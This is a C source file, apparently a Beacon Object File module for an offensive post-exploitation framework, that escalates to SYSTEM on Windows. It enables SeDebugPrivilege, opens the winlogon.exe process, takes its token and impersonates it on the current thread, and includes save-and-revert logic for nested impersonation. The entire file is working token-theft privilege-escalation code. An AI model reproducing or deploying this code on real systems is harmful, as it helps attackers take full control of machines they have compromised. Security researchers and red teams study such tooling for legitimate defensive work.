#include "bof_impersonate.h"
#include "bof_dfr.h"
#include "bof_util.h"

#define BOF_PSEUDO_CURRENT_PROCESS ((HANDLE)(LONG_PTR)-1)
#define BOF_PSEUDO_CURRENT_THREAD  ((HANDLE)(LONG_PTR)-2)

static int wstr_eq(const wchar_t *a, const wchar_t *b)
{
    while (*a && *b) {
        if (*a != *b) return 0;
        a++; b++;
    }
    return *a == *b;
}

static void enable_debug_privilege(void)
{
    HANDLE tok;
    if (!OpenProcessToken_(BOF_PSEUDO_CURRENT_PROCESS,
                           TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return;

    TOKEN_PRIVILEGES tp;
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    LookupPrivilegeValueW_(NULL, L"SeDebugPrivilege",
                           &tp.Privileges[0].Luid);
    AdjustTokenPrivileges_(tok, FALSE, &tp, 0, NULL, NULL);
    CloseHandle_(tok);
}

int bof_impersonate_token(HANDLE token, BOF_IMPERSONATION *state)
{
    HANDLE prior = NULL;

    if (!token || !state || state->active) return 0;
    /* Check access as the current thread identity first.  In the nested case
     * the thread is SYSTEM while the process may not be; OpenAsSelf=TRUE
     * checks the process token and can reject saving the SYSTEM token.  The
     * fallback preserves support for an existing low-level client token that
     * can only be opened using the process security context. */
    if (!OpenThreadToken_(BOF_PSEUDO_CURRENT_THREAD, TOKEN_IMPERSONATE,
                          FALSE, &prior)) {
        if (GetLastError_() != ERROR_NO_TOKEN &&
            !OpenThreadToken_(BOF_PSEUDO_CURRENT_THREAD, TOKEN_IMPERSONATE,
                              TRUE, &prior))
            return 0;
    }

    if (!ImpersonateLoggedOnUser_(token)) {
        if (prior) CloseHandle_(prior);
        return 0;
    }
    state->prior_token = prior;
    state->active = 1;
    return 1;
}

int bof_impersonate_system(BOF_IMPERSONATION *state)
{
    if (!state || state->active) return 0;
    enable_debug_privilege();

    HANDLE snap = CreateToolhelp32Snapshot_(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    int ok = 0;
    PROCESSENTRY32W pe;
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);

    if (Process32FirstW_(snap, &pe)) {
        do {
            if (wstr_eq(pe.szExeFile, L"winlogon.exe")) {
                HANDLE proc = OpenProcess_(PROCESS_QUERY_INFORMATION,
                                           FALSE, pe.th32ProcessID);
                if (proc) {
                    HANDLE tok;
                    if (OpenProcessToken_(proc,
                            TOKEN_DUPLICATE | TOKEN_QUERY, &tok)) {
                        ok = bof_impersonate_token(tok, state);
                        CloseHandle_(tok);
                    }
                    CloseHandle_(proc);
                }
                break;
            }
        } while (Process32NextW_(snap, &pe));
    }

    CloseHandle_(snap);
    return ok;
}

int bof_revert(BOF_IMPERSONATION *state)
{
    if (!state || !state->active) return 1;
    if (state->prior_token) {
        if (!SetThreadToken_(NULL, state->prior_token)) {
            /* A low-privilege candidate token can prevent direct restoration
             * of SYSTEM. Retry from the process identity. */
            if (!RevertToSelf_() ||
                !SetThreadToken_(NULL, state->prior_token)) return 0;
        }
        CloseHandle_(state->prior_token);
        state->prior_token = NULL;
    } else if (!RevertToSelf_()) {
        return 0;
    }
    state->active = 0;
    return 1;
}
